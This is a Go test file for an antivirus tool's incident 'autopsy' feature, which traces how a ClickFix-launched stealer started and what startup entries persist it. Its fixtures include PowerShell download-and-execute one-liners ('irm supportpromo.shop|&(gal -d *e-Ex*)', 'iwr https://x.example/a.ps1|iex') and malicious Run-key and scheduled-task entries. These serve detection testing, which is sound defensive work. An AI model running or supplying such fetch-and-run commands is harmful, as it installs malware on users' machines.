package autopsy

import (
	"strings"
	"testing"
	"time"

	"github.com/vulnix0x4/a-better-antivirus/internal/alerts"
	"github.com/vulnix0x4/a-better-antivirus/internal/autostart"
	"github.com/vulnix0x4/a-better-antivirus/internal/procinfo"
)

const (
	psExe  = `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	exeExe = `C:\Windows\explorer.exe`
	stealr = `C:\Users\u\AppData\Local\AppSetupCache158\qz2wa5k.exe`
)

// A stealer started by a ClickFix command pasted into the Run box, that
// dropped a script and set itself up to come back.
func clickFixCase() Case {
	return Case{
		AlertID: "a1", PID: 4100, Image: stealr, BaitAt: time.Now(),
		CommandLine: `"` + stealr + `"`,
		Parents: []procinfo.Parent{
			{PID: 3900, Image: psExe, CommandLine: `powershell -w h -c "irm supportpromo.shop|&(gal -d *e-Ex*)"`},
			{PID: 1200, Image: exeExe, CommandLine: exeExe},
		},
	}
}

func TestPersistenceTiesEntriesToTheProgram(t *testing.T) {
	c := clickFixCase()
	start, to := time.Now().Add(-time.Minute), time.Now()
	a := &alerts.Autopsy{Staged: []alerts.Staged{{Path: `C:\Users\u\AppData\Roaming\Fx\upd.vbs`}}}
	entries := []autostart.Entry{
		// Runs the stealer itself.
		{Kind: autostart.KindRun, Where: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, Name: "AppSetup", Command: `"` + stealr + `"`, Target: stealr},
		// Runs the script it dropped.
		{Kind: autostart.KindTask, Where: `\`, Name: "Updater", Command: `wscript.exe C:\Users\u\AppData\Roaming\Fx\upd.vbs`, Target: `C:\Windows\System32\wscript.exe`, Script: `C:\Users\u\AppData\Roaming\Fx\upd.vbs`},
		// Runs PowerShell, like the parent: must NOT be tied to it by that.
		{Kind: autostart.KindTask, Where: `\Vendor`, Name: "Maint", Command: psExe + ` -File "C:\Program Files\Vendor\m.ps1"`, Target: psExe, Script: `C:\Program Files\Vendor\m.ps1`},
		// Discord's Run entry, its key "changed while it ran": not listed.
		{Kind: autostart.KindRun, Where: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, Name: "Discord", Command: `"C:\Users\u\AppData\Local\Discord\Update.exe" --processStart Discord.exe`, Target: `C:\Users\u\AppData\Local\Discord\Update.exe`, Changed: to.Add(-10 * time.Second)},
		// A task written while it ran, running a download: listed as a lead.
		{Kind: autostart.KindTask, Where: `\`, Name: "SysHelper", Command: `powershell -w h -c "iwr https://x.example/a.ps1|iex"`, Target: psExe, Changed: to.Add(-5 * time.Second)},
		// Same, but written long before: not listed.
		{Kind: autostart.KindTask, Where: `\`, Name: "Old", Command: `powershell -c "iwr https://x.example/a.ps1|iex"`, Target: psExe, Changed: to.Add(-48 * time.Hour)},
	}
	persistence(c, a, entries, nil, map[string]bool{}, map[string]bool{}, start, to)

	got := map[string]string{}
	for _, p := range a.Persistence {
		got[p.Entry.Name] = p.Role
	}
	want := map[string]string{"AppSetup": alerts.RoleProgram, "Updater": alerts.RoleDropped, "SysHelper": alerts.RoleWhile}
	if len(got) != len(want) {
		t.Fatalf("persistence = %v, want %v", got, want)
	}
	for k, v := range want {
		if got[k] != v {
			t.Fatalf("persistence = %v, want %v", got, want)
		}
	}
	left := strings.Join(a.Left, "\n")
	for _, w := range []string{"Seen: Startup entry \"AppSetup\"", "the program ABA caught", "a file that appeared while it ran", "ABA can't prove the program did it", "Registry Editor"} {
		if !strings.Contains(left, w) {
			t.Errorf("Left is missing %q:\n%s", w, left)
		}
	}
	if sureEntries(a.Persistence) != 2 {
		t.Errorf("sure entries = %d, want 2", sureEntries(a.Persistence))
	}
}

func TestPersistenceSaysWhenNothingRunsIt(t *testing.T) {
	a := &alerts.Autopsy{}
	entries := []autostart.Entry{{Kind: autostart.KindRun, Name: "Steam", Target: `C:\Program Files (x86)\Steam\steam.exe`}}
	persistence(clickFixCase(), a, entries, nil, nil, nil, time.Now().Add(-time.Minute), time.Now())
	if len(a.Persistence) != 0 || len(a.Left) != 1 || !strings.HasPrefix(a.Left[0], "Nothing that starts by itself runs it") {
		t.Fatalf("Left = %q, Persistence = %v", a.Left, a.Persistence)
	}
}

func TestPersistenceSkipsTheHarmlessTest(t *testing.T) {
	c := clickFixCase()
	c.Test = true
	a := &alerts.Autopsy{}
	persistence(c, a, []autostart.Entry{{Kind: autostart.KindRun, Name: "x", Target: stealr}}, nil, nil, nil, time.Time{}, time.Now())
	if len(a.Left)+len(a.Persistence) != 0 {
		t.Fatal("aba test's autopsy looked at persistence")
	}
}

func TestHowItStarted(t *testing.T) {
	how := strings.Join(howItStarted(clickFixCase()), "\n")
	for _, w := range []string{"Seen: The program that started it, powershell.exe (pid 3900)", "downloads code and runs it", "irm supportpromo.shop", "Likely: that command was pasted into the Run box", "ClickFix"} {
		if !strings.Contains(how, w) {
			t.Errorf("How is missing %q:\n%s", w, how)
		}
	}
	if strings.Index(how, "Seen:") > strings.Index(how, "Likely:") {
		t.Error("what was seen must come before what it likely means")
	}

	// Pasted into a PowerShell window: nothing to read, and it says so.
	c := clickFixCase()
	c.Parents[0].CommandLine = `"` + psExe + `"`
	how = strings.Join(howItStarted(c), "\n")
	if !strings.Contains(how, "Can't tell for certain: it was started from a PowerShell window") || strings.Contains(how, "Likely: that command") {
		t.Errorf("interactive PowerShell: %s", how)
	}

	// A program you double-clicked: nothing to say.
	c.Parents = []procinfo.Parent{{PID: 1200, Image: exeExe, CommandLine: exeExe}}
	if how := howItStarted(c); len(how) != 0 {
		t.Errorf("a double-click got lines: %q", how)
	}

	// Started by Word.
	c.Parents = []procinfo.Parent{{PID: 7, Image: `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`, CommandLine: `"WINWORD.EXE" /n "C:\Users\u\Downloads\invoice.docm"`}}
	if how := strings.Join(howItStarted(c), "\n"); !strings.Contains(how, "started by WINWORD.EXE") {
		t.Errorf("Office parent: %s", how)
	}
}

// A failure in the extra checks must never cost the rest of the report.
func TestPersistenceFailureIsContained(t *testing.T) {
	a := &alerts.Autopsy{Answer: alerts.AnswerNoSign}
	h := Hooks{Autostarts: func() ([]autostart.Entry, []string) { panic("registry exploded") }}
	checkPersistence(clickFixCase(), h, a, nil, nil, time.Now().Add(-time.Minute), time.Now())
	if a.Answer != alerts.AnswerNoSign || len(a.Notes) != 1 || !strings.Contains(a.Notes[0], "couldn't be checked (registry exploded)") {
		t.Fatalf("after a panic: answer %q, notes %q", a.Answer, a.Notes)
	}
	if len(a.How) == 0 {
		t.Fatal("how it started was lost to the other check's panic")
	}
}
